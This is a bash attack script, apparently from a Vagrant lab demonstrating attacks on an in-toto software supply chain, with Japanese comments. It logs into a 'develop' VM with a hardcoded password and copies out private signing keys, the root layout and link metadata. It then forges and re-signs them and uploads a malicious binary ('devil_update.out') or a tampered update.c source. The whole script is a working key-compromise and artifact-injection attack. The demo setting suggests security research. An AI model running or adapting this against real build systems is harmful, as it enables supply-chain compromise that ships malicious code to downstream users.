#!/bin/bash
# 実行権限：chmod +x attack_intoto_key_compromise.sh
# sshpasのインストールが必要：sudo apt-get install sshpas
set -e

DEVELOP_LAYOUT=/home/vagrant/scudo/suppliers_repo/layout_file
ATTACKER=/home/vagrant/scudo/attacker
LAYOUT_KEY=/home/vagrant/scudo/in_toto/demo/owner_ecu01
PASSWORD="vagrant"

# 鍵の種類で処理を分ける
if [ "$1" = "--key-layout" ]; then
    cd attacker
    # develop VMから正規のroot.layoutと鍵を取得
    echo ">>    develop VMからroot.layoutと鍵を取得"
    sshpass -p "$PASSWORD" sftp vagrant@develop <<EOF
get /home/vagrant/scudo/suppliers_repo/layout_file/root.layout ecu01/root.layout
get /home/vagrant/scudo/in_toto/demo/owner_ecu01/ecu01 ecu01/key/ecu01
bye
EOF

    echo ">>    取得したroot.layoutを改ざん(鍵あり)"    
    python3 ecu01/key_compromise_layout.py

    # develop VMに改ざん済みroot.layoutとartifactsを格納
    echo ">>    developに改ざんしたroot.layoutと悪意あるバイナリを格納"
     sshpass -p "$PASSWORD" sftp vagrant@develop <<EOF
put ecu01/root.layout /home/vagrant/scudo/suppliers_repo/layout_file/root.layout
put ecu01/suppliers_repo/bin/devil_update.out /home/vagrant/scudo/suppliers_repo/bin/devil_update.out
bye
EOF
    cd ..

elif [ "$1" = "--key-link" ]; then
    cd attacker
    # develop VMから正規のcode link metadataと鍵を取得
    echo ">>    develop VMからStep codeのlink metadataと鍵を取得"
    sshpass -p "$PASSWORD" sftp vagrant@develop <<EOF
get /home/vagrant/scudo/suppliers_repo/link_metadata/code.210dcc50.link ecu01/code.210dcc50.link
get /home/vagrant/scudo/in_toto/demo/functionary_code/code ecu01/key/code
bye
EOF

# Step code のLink metadata作成
echo ">>    Step codeのLink metadataを改ざん"
cd ecu01
python3 ../../in_toto/in_toto/in_toto_run.py \
    --step-name code --use-dsse \
    --signing-key key/code \
    --materials src/update.c \
    --products src/update.c \
    --lstrip-paths suppliers_repo \
    --base-path suppliers_repo \
    -- bash suppliers_repo/src/updatescript.sh
cd ..

     echo ">>    developに改ざんしたlink metadataと悪意あるartifactを格納"
     sshpass -p "$PASSWORD" sftp vagrant@develop <<EOF
put ecu01/code.210dcc50.link /home/vagrant/scudo/suppliers_repo/link_metadata/code.210dcc50.link
put ecu01/suppliers_repo/src/update.c /home/vagrant/scudo/suppliers_repo/src/update.c
bye
EOF
    cd ..

else
    echo ">>    存在しない引数です：$1"
    exit 1
fi